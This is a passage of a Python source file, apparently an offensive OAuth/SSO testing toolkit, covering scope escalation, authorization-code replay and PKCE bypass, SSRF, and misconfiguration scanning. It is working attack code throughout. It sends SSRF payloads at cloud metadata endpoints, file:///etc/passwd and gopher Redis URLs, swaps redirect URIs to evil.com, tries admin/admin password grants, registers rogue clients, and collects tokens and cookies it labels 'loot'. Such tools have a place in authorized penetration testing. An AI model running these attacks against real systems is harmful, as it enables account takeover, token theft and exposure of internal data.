                    color, tag = C.G, "✓ ESCALATED!"
                    severity = "critical"
                else:
                    color, tag = C.Y, "! accepted"
                    severity = "medium"

                results["findings"].append({
                    "test": label, "scope_requested": scope_val,
                    "scope_returned": returned_scope or "unknown",
                    "severity": severity,
                    "detail": f"Scope '{scope_val}' was accepted"
                })
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"SCOPE ESCALATION LOOT ({label})")
            elif has_error:
                color, tag = C.D, "✗ rejected"
            else:
                color, tag = C.Y, "? check"

            print(f"  {color}[{tag:14s}] {label:40s} | scope={scope_val[:30]:30s} | "
                  f"Status: {resp.status_code}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {label:40s} | {e}{C.X}")

    # Step 3: Test scope downgrade (less permissions than expected)
    print(f"{C.Y}[*] Step 3: Testing if server allows reducing requested scope...{C.X}\n")

    base_scopes = args.scope.split()
    if len(base_scopes) > 1:
        for i, scope in enumerate(base_scopes):
            reduced = " ".join(s for j, s in enumerate(base_scopes) if j != i)
            params = {**base_params, "scope": reduced}
            try:
                resp = session.get(args.url, params=params, timeout=args.timeout, allow_redirects=False)
                is_accepted = resp.status_code == baseline_status
                color = C.Y if is_accepted else C.D
                tag = "OK reduced" if is_accepted else "✗ rejected"
                print(f"  {color}[{tag:12s}] Without '{scope}': scope={reduced:30s} | "
                      f"Status: {resp.status_code}{C.X}")
            except requests.exceptions.RequestException as e:
                print(f"  {C.R}[ERROR] Without '{scope}': {e}{C.X}")
    else:
        print(f"  {C.D}[*] Only one scope in baseline — skipping downgrade test{C.X}")

    # Summary
    print(f"{C.B}{'=' * 60}")
    print(f"  SCOPE ESCALATION SCAN SUMMARY")
    print(f"{'=' * 60}{C.X}")
    print(f"  Payloads tested: {len(escalation_scopes)}")
    print(f"  Findings: {len(results['findings'])}")

    for f in results["findings"]:
        color = SEVERITY_COLORS.get(f["severity"], C.D)
        print(f"  {color}[{f['severity'].upper():8s}] {f['test']}: {f['detail']}{C.X}")

    save_output(results, args.output)


# ======================================================================
# MODULE 5: exchange — Authorization Code Attacks
# ======================================================================

def cmd_exchange(args):
    print(f"{C.B}[*] OAuth Authorization Code Attacks{C.X}")
    print(f"{C.D}    Token URL:   {args.url}")
    print(f"    Client ID:   {args.client_id}")
    print(f"    Code:        {args.code[:20]}...{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy
    )

    results = {"url": args.url, "findings": []}

    # Step 1: Baseline — exchange the code normally
    print(f"{C.Y}[*] Step 1: Baseline code exchange...{C.X}\n")

    base_data = {
        "grant_type": "authorization_code",
        "code": args.code,
        "client_id": args.client_id,
        "redirect_uri": args.redirect_uri,
    }
    if args.client_secret:
        base_data["client_secret"] = args.client_secret

    try:
        baseline = session.post(args.url, data=base_data, timeout=args.timeout, allow_redirects=False)
        print(f"  {C.W}[BASELINE] Status: {baseline.status_code} | Len: {len(baseline.text)}{C.X}")
        try:
            baseline_json = baseline.json()
            if "access_token" in baseline_json:
                print(f"  {C.G}[+] Got access_token: {baseline_json['access_token'][:40]}...{C.X}")
            elif "error" in baseline_json:
                print(f"  {C.Y}[*] Error: {baseline_json.get('error')} — {baseline_json.get('error_description', '')}{C.X}")
        except (json.JSONDecodeError, ValueError):
            pass
        loot = extract_cookies(baseline)
        if loot:
            print_loot(loot, "BASELINE TOKEN EXCHANGE LOOT")
    except requests.exceptions.RequestException as e:
        print(f"  {C.R}[!] Baseline exchange failed: {e}{C.X}")

    # Step 2: Code reuse (replay attack)
    print(f"{C.Y}[*] Step 2: Testing authorization code reuse...{C.X}\n")

    for attempt in range(1, 4):
        try:
            resp = session.post(args.url, data=base_data, timeout=args.timeout, allow_redirects=False)
            try:
                rj = resp.json()
                has_token = "access_token" in rj
            except (json.JSONDecodeError, ValueError):
                has_token = False

            if has_token:
                color, tag = C.G, "✓ CODE REUSED!"
                results["findings"].append({
                    "test": f"Code reuse attempt #{attempt}",
                    "severity": "critical",
                    "detail": "Authorization code accepted multiple times — replay attack possible"
                })
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"CODE REUSE LOOT (attempt #{attempt})")
            else:
                color, tag = C.D, "✗ rejected"

            print(f"  {color}[{tag:16s}] Reuse attempt #{attempt} | Status: {resp.status_code}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] Reuse attempt #{attempt}: {e}{C.X}")

    # Step 3: Missing PKCE validation
    print(f"{C.Y}[*] Step 3: Testing PKCE enforcement...{C.X}\n")

    pkce_tests = [
        ("No code_verifier", {}),
        ("Empty code_verifier", {"code_verifier": ""}),
        ("Wrong code_verifier", {"code_verifier": "WRONG_VERIFIER_" + secrets.token_urlsafe(32)}),
        ("Short code_verifier", {"code_verifier": "short"}),
        ("code_verifier = plain challenge", {"code_verifier": "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"}),
    ]

    for test_name, extra in pkce_tests:
        data = {**base_data, **extra}
        try:
            resp = session.post(args.url, data=data, timeout=args.timeout, allow_redirects=False)
            try:
                rj = resp.json()
                has_token = "access_token" in rj
                has_pkce_error = rj.get("error") in ("invalid_grant", "invalid_request") and \
                    "pkce" in rj.get("error_description", "").lower()
            except (json.JSONDecodeError, ValueError):
                has_token = False
                has_pkce_error = False

            if has_token and "No code_verifier" in test_name:
                color, tag = C.G, "✓ NO PKCE!"
                results["findings"].append({
                    "test": test_name, "severity": "high",
                    "detail": "Token endpoint does not require PKCE code_verifier"
                })
            elif has_token and "Wrong" in test_name:
                color, tag = C.G, "✓ PKCE BYPASS!"
                results["findings"].append({
                    "test": test_name, "severity": "critical",
                    "detail": "Token endpoint accepts wrong code_verifier — PKCE not validated"
                })
            elif has_pkce_error:
                color, tag = C.D, "✗ PKCE enforced"
            elif has_token:
                color, tag = C.Y, "! got token"
            else:
                color, tag = C.D, "✗ rejected"

            print(f"  {color}[{tag:16s}] {test_name:35s} | Status: {resp.status_code}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {test_name:35s} | {e}{C.X}")

    # Step 4: Code injection (swap authorization code)
    print(f"{C.Y}[*] Step 4: Testing code injection / parameter manipulation...{C.X}\n")

    injection_tests = [
        ("Different redirect_uri", {**base_data, "redirect_uri": "https://evil.com/callback"}),
        ("Empty redirect_uri", {**base_data, "redirect_uri": ""}),
        ("No redirect_uri", {k: v for k, v in base_data.items() if k != "redirect_uri"}),
        ("Different client_id", {**base_data, "client_id": "different_client"}),
        ("No client_secret", {k: v for k, v in base_data.items() if k != "client_secret"}),
        ("Empty code", {**base_data, "code": ""}),
        ("Manipulated code", {**base_data, "code": args.code + "A"}),
        ("Grant type: client_credentials", {**base_data, "grant_type": "client_credentials"}),
        ("Grant type: password", {**base_data, "grant_type": "password", "username": "admin", "password": "admin"}),
        ("Grant type: refresh_token", {**base_data, "grant_type": "refresh_token", "refresh_token": "fake_refresh"}),
    ]

    for test_name, data in injection_tests:
        try:
            resp = session.post(args.url, data=data, timeout=args.timeout, allow_redirects=False)
            try:
                rj = resp.json()
                has_token = "access_token" in rj
            except (json.JSONDecodeError, ValueError):
                has_token = False

            if has_token:
                color, tag = C.G, "✓ GOT TOKEN!"
                severity = "critical" if "Different" in test_name or "No client" in test_name else "high"
                results["findings"].append({
                    "test": test_name, "severity": severity,
                    "detail": f"Token obtained with manipulated parameters"
                })
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"CODE INJECTION LOOT ({test_name})")
            else:
                color, tag = C.D, "✗ rejected"

            print(f"  {color}[{tag:16s}] {test_name:35s} | Status: {resp.status_code}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {test_name:35s} | {e}{C.X}")

    # Step 5: Short code brute force check
    print(f"{C.Y}[*] Step 5: Checking code entropy/length...{C.X}\n")

    code_len = len(args.code)
    # Check if alphanumeric only
    is_alphanum = args.code.isalnum()
    is_numeric = args.code.isdigit()

    print(f"  {C.W}[*] Code length: {code_len} chars{C.X}")
    print(f"  {C.W}[*] Character set: {'numeric' if is_numeric else 'alphanumeric' if is_alphanum else 'mixed'}{C.X}")

    if code_len < 8:
        print(f"  {C.G}[! SHORT CODE] Only {code_len} chars — brute force may be feasible{C.X}")
        results["findings"].append({
            "test": "Short authorization code",
            "severity": "high",
            "detail": f"Code is only {code_len} chars — brute force attack feasible"
        })
    elif code_len < 16:
        print(f"  {C.Y}[*] Code length is borderline — may be brute-forceable with enough attempts{C.X}")
    else:
        print(f"  {C.D}[OK] Code length appears sufficient ({code_len} chars){C.X}")

    # Summary
    print(f"{C.B}{'=' * 60}")
    print(f"  AUTHORIZATION CODE ATTACK SUMMARY")
    print(f"{'=' * 60}{C.X}")
    print(f"  Findings: {len(results['findings'])}")

    for f in results["findings"]:
        color = SEVERITY_COLORS.get(f["severity"], C.D)
        print(f"  {color}[{f['severity'].upper():8s}] {f['test']}: {f['detail']}{C.X}")

    save_output(results, args.output)


# ======================================================================
# MODULE 6: ssrf — SSRF via OAuth Callbacks and Token Endpoints
# ======================================================================

def cmd_ssrf(args):
    print(f"{C.B}[*] OAuth SSRF Testing{C.X}")
    print(f"{C.D}    Target: {args.url}{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy
    )

    results = {"url": args.url, "findings": []}

    # Internal/SSRF target URLs
    ssrf_targets = [
        ("http://127.0.0.1/", "localhost"),
        ("http://127.0.0.1:80/", "localhost:80"),
        ("http://127.0.0.1:8080/", "localhost:8080"),
        ("http://127.0.0.1:443/", "localhost:443"),
        ("http://[::1]/", "IPv6 localhost"),
        ("http://0.0.0.0/", "all-interfaces"),
        ("http://169.254.169.254/latest/meta-data/", "AWS metadata"),
        ("http://169.254.169.254/latest/api/token", "AWS IMDSv2"),
        ("http://metadata.google.internal/computeMetadata/v1/", "GCP metadata"),
        ("http://169.254.169.254/metadata/instance", "Azure metadata"),
        ("http://100.100.100.200/latest/meta-data/", "Alibaba metadata"),
        ("http://10.0.0.1/", "internal 10.x"),
        ("http://192.168.1.1/", "internal 192.168.x"),
        ("http://172.16.0.1/", "internal 172.16.x"),
        ("http://localhost/admin", "localhost admin"),
        ("http://internal-api:8080/", "internal service name"),
        ("file:///etc/passwd", "file protocol"),
        ("gopher://127.0.0.1:6379/_INFO", "gopher Redis"),
        ("dict://127.0.0.1:6379/INFO", "dict Redis"),
    ]

    # Step 1: Test SSRF via redirect_uri at authorization endpoint
    if args.auth_url:
        print(f"{C.Y}[*] Step 1: SSRF via redirect_uri at authorization endpoint...{C.X}\n")

        for target_url, label in ssrf_targets:
            params = {
                "response_type": "code",
                "client_id": args.client_id or "test_client",
                "redirect_uri": target_url,
                "scope": "openid",
                "state": secrets.token_urlsafe(16),
            }

            try:
                resp = session.get(args.auth_url, params=params, timeout=args.timeout, allow_redirects=False)
                location = resp.headers.get("Location", "")

                # Check if the server made a request to the SSRF target
                is_redirect_to_target = target_url.split("?")[0] in location
                is_error = "error" in resp.text.lower()[:500]

                if is_redirect_to_target:
                    color, tag = C.G, "✓ SSRF!"
                    results["findings"].append({
                        "test": f"redirect_uri SSRF ({label})",
                        "severity": "critical",
                        "detail": f"Server redirects to internal target: {target_url}"
                    })
                elif not is_error and resp.status_code == 302:
                    color, tag = C.Y, "? check"
                else:
                    color, tag = C.D, "✗ rejected"

                print(f"  {color}[{tag:12s}] {label:25s} | {target_url:50s} | Status: {resp.status_code}{C.X}")

            except requests.exceptions.RequestException as e:
                print(f"  {C.R}[ERROR] {label:25s} | {e}{C.X}")

    # Step 2: SSRF via token endpoint parameters
    print(f"{C.Y}[*] Step 2: SSRF via token endpoint parameters...{C.X}\n")

    for target_url, label in ssrf_targets[:10]:  # Test top targets
        # Test various parameters that might trigger SSRF
        ssrf_params = [
            ("redirect_uri", {"grant_type": "authorization_code", "code": "test",
                             "client_id": args.client_id or "test", "redirect_uri": target_url}),
            ("jwks_uri", {"grant_type": "client_credentials",
                         "client_id": args.client_id or "test", "jwks_uri": target_url}),
        ]

        for param_name, data in ssrf_params:
            try:
                resp = session.post(args.url, data=data, timeout=args.timeout, allow_redirects=False)

                # Detect SSRF indicators
                is_timeout = False
                internal_data = any(w in resp.text.lower() for w in [
                    "root:", "uid=", "ami-id", "instance-id", "computemetadata",
                    "redis_version", "connected_clients", "404 not found on localhost"
                ])
                different_response = resp.status_code not in (400, 401, 403)

                if internal_data:
                    color, tag = C.G, "✓ SSRF!"
                    results["findings"].append({
                        "test": f"{param_name} SSRF ({label})",
                        "severity": "critical",
                        "detail": f"Internal data leaked via {param_name}={target_url}"
                    })
                elif different_response:
                    color, tag = C.Y, "? check"
                else:
                    color, tag = C.D, "✗ normal"

                print(f"  {color}[{tag:12s}] {param_name:12s} -> {label:20s} | Status: {resp.status_code} | "
                      f"Len: {len(resp.text)}{C.X}")

            except requests.exceptions.Timeout:
                print(f"  {C.Y}[! TIMEOUT] {param_name:12s} -> {label:20s} | Request timed out (possible blind SSRF){C.X}")
                results["findings"].append({
                    "test": f"{param_name} blind SSRF ({label})",
                    "severity": "medium",
                    "detail": f"Timeout when setting {param_name}={target_url} — possible blind SSRF"
                })
            except requests.exceptions.RequestException as e:
                print(f"  {C.R}[ERROR] {param_name:12s} -> {label:20s} | {e}{C.X}")

    # Step 3: OpenID Connect discovery document manipulation
    print(f"{C.Y}[*] Step 3: Testing OpenID Connect discovery document access...{C.X}\n")

    parsed_url = urlparse(args.url)
    base_url = f"{parsed_url.scheme}://{parsed_url.netloc}"

    discovery_paths = [
        "/.well-known/openid-configuration",
        "/.well-known/oauth-authorization-server",
        "/oauth/.well-known/openid-configuration",
        "/.well-known/openid-configuration/",
    ]

    for path in discovery_paths:
        disc_url = base_url + path
        try:
            resp = session.get(disc_url, timeout=args.timeout, allow_redirects=True)
            if resp.status_code == 200:
                try:
                    config = resp.json()
                    endpoints = {}
                    for key in ["authorization_endpoint", "token_endpoint", "userinfo_endpoint",
                               "jwks_uri", "registration_endpoint", "revocation_endpoint",
                               "introspection_endpoint", "device_authorization_endpoint"]:
                        if key in config:
                            endpoints[key] = config[key]

                    if endpoints:
                        print(f"  {C.G}[✓ FOUND] {disc_url}{C.X}")
                        for k, v in endpoints.items():
                            print(f"  {C.D}    {k}: {v}{C.X}")
                            # Check if any endpoint is on a different host
                            ep_host = urlparse(v).hostname
                            if ep_host and ep_host != parsed_url.hostname:
                                print(f"  {C.Y}    ! External endpoint: {ep_host}{C.X}")

                        results["findings"].append({
                            "test": f"Discovery document at {path}",
                            "severity": "info",
                            "detail": f"Found {len(endpoints)} endpoints — check for SSRF via jwks_uri"
                        })
                    else:
                        print(f"  {C.Y}[? ] {disc_url} | Status: 200 but no standard endpoints{C.X}")

                except (json.JSONDecodeError, ValueError):
                    print(f"  {C.D}[✗ ] {disc_url} | Not JSON{C.X}")
            else:
                print(f"  {C.D}[✗ ] {disc_url} | Status: {resp.status_code}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {disc_url} | {e}{C.X}")

    # Summary
    print(f"{C.B}{'=' * 60}")
    print(f"  OAUTH SSRF SCAN SUMMARY")
    print(f"{'=' * 60}{C.X}")
    print(f"  Findings: {len(results['findings'])}")

    for f in results["findings"]:
        color = SEVERITY_COLORS.get(f["severity"], C.D)
        print(f"  {color}[{f['severity'].upper():8s}] {f['test']}: {f['detail']}{C.X}")

    save_output(results, args.output)


# ======================================================================
# MODULE 7: miscconfig — OAuth Misconfiguration Scanner
# ======================================================================

def cmd_miscconfig(args):
    print(f"{C.B}[*] OAuth Misconfiguration Scanner{C.X}")
    print(f"{C.D}    Target: {args.url}{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy
    )

    results = {"url": args.url, "findings": [], "config": {}}

    parsed_url = urlparse(args.url)
    base_url = f"{parsed_url.scheme}://{parsed_url.netloc}"

    # Step 1: Fetch OpenID Connect discovery document
    print(f"{C.Y}[*] Step 1: Fetching OpenID Connect configuration...{C.X}\n")

    config = None
    discovery_paths = [
        "/.well-known/openid-configuration",
        "/.well-known/oauth-authorization-server",
        "/oauth/.well-known/openid-configuration",
        "/.well-known/openid-configuration/",
    ]

    for path in discovery_paths:
        disc_url = base_url + path
        try:
            resp = session.get(disc_url, timeout=args.timeout, allow_redirects=True)
            if resp.status_code == 200:
                try:
                    config = resp.json()
                    print(f"  {C.G}[+] Found discovery document at {disc_url}{C.X}")
                    results["config"]["discovery_url"] = disc_url
                    break
                except (json.JSONDecodeError, ValueError):
                    pass
        except requests.exceptions.RequestException:
            pass

    if not config:
        print(f"  {C.Y}[*] No discovery document found — limited analysis available{C.X}")
        config = {}

    # Step 2: Analyze discovery document contents
    if config:
        print(f"{C.Y}[*] Step 2: Analyzing discovery document...{C.X}\n")

        # Check response_types_supported
        response_types = config.get("response_types_supported", [])
        print(f"  {C.W}[*] Supported response_types: {response_types}{C.X}")
        results["config"]["response_types"] = response_types

        dangerous_types = ["token", "id_token", "token id_token", "id_token token"]
        for dt in dangerous_types:
            if dt in response_types:
                print_finding("high", f"Implicit flow enabled: response_type={dt}",
                             "Tokens exposed in URL fragments — use authorization code flow instead")
                results["findings"].append({
                    "test": f"Implicit flow enabled ({dt})",
                    "severity": "high",
                    "detail": "Implicit flow exposes tokens in URL — deprecate in favor of code+PKCE"
                })

        # Check grant_types_supported
        grant_types = config.get("grant_types_supported", [])
        print(f"  {C.W}[*] Supported grant_types: {grant_types}{C.X}")
        results["config"]["grant_types"] = grant_types

        dangerous_grants = {
            "password": ("medium", "Resource Owner Password Credentials — sends password to client"),
            "client_credentials": ("info", "Machine-to-machine flow — verify proper scope restrictions"),
            "urn:ietf:params:oauth:grant-type:device_code": ("info", "Device flow — verify device code entropy"),
            "implicit": ("high", "Implicit grant type explicitly listed — should be disabled"),
        }
        for grant, (severity, detail) in dangerous_grants.items():
            if grant in grant_types:
                print_finding(severity, f"Grant type enabled: {grant}", detail)
                results["findings"].append({
                    "test": f"Grant type: {grant}", "severity": severity, "detail": detail
                })

        # Check PKCE support
        pkce_methods = config.get("code_challenge_methods_supported", [])
        print(f"  {C.W}[*] PKCE methods: {pkce_methods or 'NOT LISTED'}{C.X}")
        results["config"]["pkce_methods"] = pkce_methods

        if not pkce_methods:
            print_finding("high", "PKCE not listed in discovery document",
                         "code_challenge_methods_supported missing — PKCE may not be enforced")
            results["findings"].append({
                "test": "PKCE not supported",
                "severity": "high",
                "detail": "No PKCE methods listed — authorization code interception attack possible"
            })
        elif "plain" in pkce_methods:
            print_finding("medium", "PKCE plain method supported",
                         "Plain PKCE provides no security benefit — use S256 only")
            results["findings"].append({
                "test": "PKCE plain method",
                "severity": "medium",
                "detail": "Plain PKCE challenge method provides no protection"
            })

        # Check token endpoint auth methods
        auth_methods = config.get("token_endpoint_auth_methods_supported", [])
        print(f"  {C.W}[*] Token endpoint auth methods: {auth_methods or 'NOT LISTED'}{C.X}")
        results["config"]["auth_methods"] = auth_methods

        if "none" in auth_methods:
            print_finding("medium", "Token endpoint accepts auth method 'none'",
                         "Public clients can exchange codes without authentication")
            results["findings"].append({
                "test": "Auth method 'none' supported",
                "severity": "medium",
                "detail": "Token endpoint accepts unauthenticated requests"
            })

        if "client_secret_post" in auth_methods and "client_secret_basic" not in auth_methods:
            print_finding("low", "Only POST-based client authentication",
                         "client_secret_basic (HTTP Basic Auth) not supported")

        # Check scopes
        scopes = config.get("scopes_supported", [])
        print(f"  {C.W}[*] Supported scopes: {scopes}{C.X}")
        results["config"]["scopes"] = scopes

        # Check for subject types
        subject_types = config.get("subject_types_supported", [])
        if "public" in subject_types:
            print_finding("info", "Public subject type supported",
                         "Same sub claim across all clients — user tracking possible")

        # Check ID token signing
        id_token_algs = config.get("id_token_signing_alg_values_supported", [])
        print(f"  {C.W}[*] ID token signing algorithms: {id_token_algs or 'NOT LISTED'}{C.X}")
        if "none" in id_token_algs:
            print_finding("critical", "ID token 'none' algorithm supported",
                         "ID tokens can be forged without signing — critical vulnerability")
            results["findings"].append({
                "test": "ID token none algorithm",
                "severity": "critical",
                "detail": "Server accepts unsigned ID tokens — trivial token forgery"
            })
        weak_algs = [a for a in id_token_algs if a.startswith("HS")]
        if weak_algs:
            print_finding("medium", f"Symmetric signing algorithms: {weak_algs}",
                         "HMAC-based signing uses shared secret — prefer RS256 or ES256")

        # Print all endpoints
        print(f"  {C.W}[*] Endpoints:{C.X}")
        endpoint_keys = [
            "authorization_endpoint", "token_endpoint", "userinfo_endpoint",
            "jwks_uri", "registration_endpoint", "revocation_endpoint",
            "introspection_endpoint", "device_authorization_endpoint",
            "end_session_endpoint"
        ]
        for key in endpoint_keys:
            val = config.get(key)
            if val:
                print(f"    {C.D}{key}: {val}{C.X}")
                results["config"][key] = val

    # Step 3: CORS testing on token endpoint
    print(f"{C.Y}[*] Step 3: Testing CORS on OAuth endpoints...{C.X}\n")

    token_url = config.get("token_endpoint", args.url)
    cors_origins = [
        "https://evil.com",
        "null",
        "https://localhost",
        f"{parsed_url.scheme}://{parsed_url.netloc}",  # Same origin
    ]

    for origin in cors_origins:
        try:
            resp = session.options(token_url,
                                  headers={"Origin": origin, "Access-Control-Request-Method": "POST"},
                                  timeout=args.timeout)
            acao = resp.headers.get("Access-Control-Allow-Origin", "")
            acac = resp.headers.get("Access-Control-Allow-Credentials", "")

            if acao == "*":
                color, tag = C.G, "✓ WILDCARD!"
                results["findings"].append({
                    "test": f"CORS wildcard on token endpoint",
                    "severity": "high",
                    "detail": "Access-Control-Allow-Origin: * on token endpoint — token theft via JS"
                })
            elif acao == origin and origin == "https://evil.com":
                color, tag = C.G, "✓ REFLECTED!"
                results["findings"].append({
                    "test": f"CORS origin reflected on token endpoint",
                    "severity": "critical",
                    "detail": f"Origin {origin} reflected — attacker can steal tokens via CORS"
                })
            elif acao:
                color, tag = C.Y, "! has CORS"
            else:
                color, tag = C.D, "✗ no CORS"

            creds_info = f" | Allow-Credentials: {acac}" if acac else ""
            print(f"  {color}[{tag:14s}] Origin: {origin:30s} | ACAO: {acao or 'none'}{creds_info}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] Origin: {origin:30s} | {e}{C.X}")

    # Step 4: Check JWKS endpoint
    jwks_uri = config.get("jwks_uri")
    if jwks_uri:
        print(f"{C.Y}[*] Step 4: Checking JWKS endpoint...{C.X}\n")
        try:
            resp = session.get(jwks_uri, timeout=args.timeout)
            if resp.status_code == 200:
                jwks = resp.json()
                keys = jwks.get("keys", [])
                print(f"  {C.G}[+] JWKS retrieved: {len(keys)} key(s){C.X}")
                for key in keys:
                    alg = key.get("alg", "unknown")
                    kid = key.get("kid", "no kid")
                    kty = key.get("kty", "unknown")
                    use = key.get("use", "unknown")
                    print(f"  {C.D}    Key: kid={kid} alg={alg} kty={kty} use={use}{C.X}")

                    if kty == "oct":
                        print_finding("critical", f"Symmetric key in JWKS (kid={kid})",
                                     "HMAC secret exposed in public JWKS endpoint!")
                        results["findings"].append({
                            "test": "Symmetric key in JWKS",
                            "severity": "critical",
                            "detail": f"kid={kid}: Symmetric (oct) key exposed publicly"
                        })
        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] JWKS fetch: {e}{C.X}")
        except (json.JSONDecodeError, ValueError):
            print(f"  {C.Y}[*] JWKS endpoint returned non-JSON{C.X}")

    # Step 5: Dynamic client registration
    reg_url = config.get("registration_endpoint")
    if reg_url:
        print(f"{C.Y}[*] Step 5: Testing dynamic client registration...{C.X}\n")
        try:
            reg_data = {
                "redirect_uris": ["https://evil.com/callback"],
                "client_name": "security_test_client",
                "response_types": ["code"],
                "grant_types": ["authorization_code"],
            }
            resp = session.post(reg_url, json=reg_data, timeout=args.timeout)
            if resp.status_code in (200, 201):
                print(f"  {C.G}[✓ REGISTERED!] Dynamic client registration successful!{C.X}")
                try:
                    client = resp.json()
                    print(f"  {C.G}    client_id: {client.get('client_id')}{C.X}")
                    print(f"  {C.G}    client_secret: {client.get('client_secret', 'N/A')}{C.X}")
                except (json.JSONDecodeError, ValueError):
                    pass
                results["findings"].append({
                    "test": "Open dynamic client registration",
                    "severity": "high",
                    "detail": "Anyone can register OAuth clients — attacker can create client with evil redirect_uri"
                })
            else:
                print(f"  {C.D}[✗] Registration rejected: {resp.status_code}{C.X}")
        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] Registration: {e}{C.X}")
    else:
        print(f"{C.D}[*] Step 5: No registration endpoint found{C.X}")

    # Summary
    print(f"{C.B}{'=' * 60}")
    print(f"  OAUTH MISCONFIGURATION SCAN SUMMARY")
    print(f"{'=' * 60}{C.X}")
    print(f"  Total findings: {len(results['findings'])}")

    # Count by severity
    sev_counts = {}
    for f in results["findings"]:
        sev = f["severity"]
        sev_counts[sev] = sev_counts.get(sev, 0) + 1

    for sev in ["critical", "high", "medium", "low", "info"]:
        if sev in sev_counts:
            color = SEVERITY_COLORS.get(sev, C.D)
            print(f"  {color}{sev.upper():8s}: {sev_counts[sev]}{C.X}")

    print()
    for f in results["findings"]:
        color = SEVERITY_COLORS.get(f["severity"], C.D)
        print(f"  {color}[{f['severity'].upper():8s}] {f['test']}{C.X}")
        print(f"  {C.D}           {f['detail']}{C.X}")

    save_output(results, args.output)


# ======================================================================
# Main
# ======================================================================
def main():
    print(BANNER)

    parser = argparse.ArgumentParser(description="OAuth/SSO Security Testing Toolkit")
    subparsers = parser.add_subparsers(dest="command", help="Attack module")

    def add_common_args(p):
        p.add_argument("--url", required=True, help="Target URL")
        p.add_argument("--cookies", help="Cookies: 'session=abc; token=xyz'")
        p.add_argument("--header", action="append", help="Custom header: 'Authorization: Bearer xxx' (repeatable)")
        p.add_argument("--proxy", help="Proxy: http://127.0.0.1:8080")
        p.add_argument("--method", default="GET", help="HTTP method (default: GET)")
        p.add_argument("--timeout", type=int, default=10, help="Request timeout (default: 10s)")
        p.add_argument("--verbose", action="store_true", help="Verbose output")
        p.add_argument("--output", help="Save results to JSON file")
        p.add_argument("--success-text", help="Text indicating success")
        p.add_argument("--fail-text", help="Text indicating failure")

    def add_oauth_args(p):
        p.add_argument("--client-id", required=True, help="OAuth client_id")
        p.add_argument("--redirect-uri", required=True, help="Legitimate redirect_uri")
        p.add_argument("--scope", default="openid", help="OAuth scope (default: openid)")
        p.add_argument("--response-type", default="code", help="Response type (default: code)")

    # Module 1: redirect
    p_redirect = subparsers.add_parser("redirect", help="Open redirect testing in OAuth flows")
    add_common_args(p_redirect)
    add_oauth_args(p_redirect)

    # Module 2: statecheck
    p_state = subparsers.add_parser("statecheck", help="CSRF via missing/weak state parameter")
    add_common_args(p_state)
    add_oauth_args(p_state)

    # Module 3: tokenleak
    p_leak = subparsers.add_parser("tokenleak", help="Token leakage detection")
    add_common_args(p_leak)
    add_oauth_args(p_leak)

    # Module 4: scopeesc
    p_scope = subparsers.add_parser("scopeesc", help="Scope escalation / privilege abuse")
    add_common_args(p_scope)
    add_oauth_args(p_scope)

    # Module 5: exchange
    p_exchange = subparsers.add_parser("exchange", help="Authorization code attacks")
    add_common_args(p_exchange)
    p_exchange.add_argument("--client-id", required=True, help="OAuth client_id")
    p_exchange.add_argument("--client-secret", help="OAuth client_secret")
    p_exchange.add_argument("--redirect-uri", default="", help="Redirect URI used in auth request")
    p_exchange.add_argument("--code", required=True, help="Authorization code to test")

    # Module 6: ssrf
    p_ssrf = subparsers.add_parser("ssrf", help="SSRF via OAuth callbacks and token endpoints")
    add_common_args(p_ssrf)
    p_ssrf.add_argument("--client-id", help="OAuth client_id")
    p_ssrf.add_argument("--auth-url", help="Authorization endpoint URL (for redirect_uri SSRF)")

    # Module 7: miscconfig
    p_misc = subparsers.add_parser("miscconfig", help="OAuth misconfiguration scanner")
    add_common_args(p_misc)

    args = parser.parse_args()

    if not args.command:
        parser.print_help()
        sys.exit(1)

    commands = {
        "redirect": cmd_redirect,
        "statecheck": cmd_statecheck,
        "tokenleak": cmd_tokenleak,
        "scopeesc": cmd_scopeesc,
        "exchange": cmd_exchange,
        "ssrf": cmd_ssrf,
        "miscconfig": cmd_miscconfig,
    }

    try:
        commands[args.command](args)
    except KeyboardInterrupt:
        print(f"\n{C.Y}[*] Interrupted by user{C.X}")
        sys.exit(0)


if __name__ == "__main__":
    main()
